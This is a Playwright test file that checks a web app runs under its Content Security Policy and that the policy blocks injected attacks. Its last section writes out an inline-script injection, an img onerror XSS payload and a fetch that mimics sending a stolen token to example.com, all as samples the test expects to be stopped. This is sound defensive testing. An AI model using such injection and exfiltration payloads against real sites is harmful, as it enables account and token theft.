import { expect, test } from '@playwright/test';
import { signInStaff } from './helpers';

const APP = 'http://127.0.0.1:4173';

test('the built app works under its security policy, and the policy stops an injected script', async ({
  page,
}) => {
  const blocked: string[] = [];
  page.on('console', (m) => {
    if (/Content Security Policy/i.test(m.text())) blocked.push(m.text());
  });
  // The public pages use drawings, WebGL and a sandboxed frame: all must work under the policy.
  await page.goto(APP);
  await page.getByRole('heading', { name: /Six chapters/ }).scrollIntoViewIfNeeded(); // the photo pile loads when it is near
  await expect(page.getByRole('group', { name: /Pictures from the sample/ })).toBeVisible();
  await page.setViewportSize({ width: 1280, height: 860 });
  await page.goto(`${APP}/sample`);
  const book = page.frameLocator('iframe[title="Sample book"]');
  const drawing = book.getByRole('img').first();
  await expect(drawing).toBeAttached();
  expect(
    await drawing.evaluate((i: HTMLImageElement) => i.decode().then(() => i.naturalWidth)),
  ).toBe(1600);
  // Real sign-in: reaches Supabase, and /verify is a page only this build serves.
  await page.goto(`${APP}/sign-in?next=/production`);
  await signInStaff(page, 'staff3@storybook.test');
  await expect(page.getByRole('link', { name: 'Production' })).toBeVisible();
  expect(blocked).toEqual([]);

  const result = await page.evaluate(async () => {
    const w = window as unknown as { hacked?: string };
    const inline = document.createElement('script');
    inline.textContent = "window.hacked = 'inline'";
    document.body.append(inline);
    const box = document.createElement('div');
    box.innerHTML = '<img src="x:" onerror="window.hacked = \'handler\'">';
    document.body.append(box);
    const sent = await fetch('https://example.com/?stolen=token').then(
      () => 'sent',
      () => 'blocked',
    );
    await new Promise((r) => setTimeout(r, 300));
    return { hacked: w.hacked, sent };
  });
  expect(result).toEqual({ hacked: undefined, sent: 'blocked' });
  expect(blocked.length).toBeGreaterThanOrEqual(3);
});
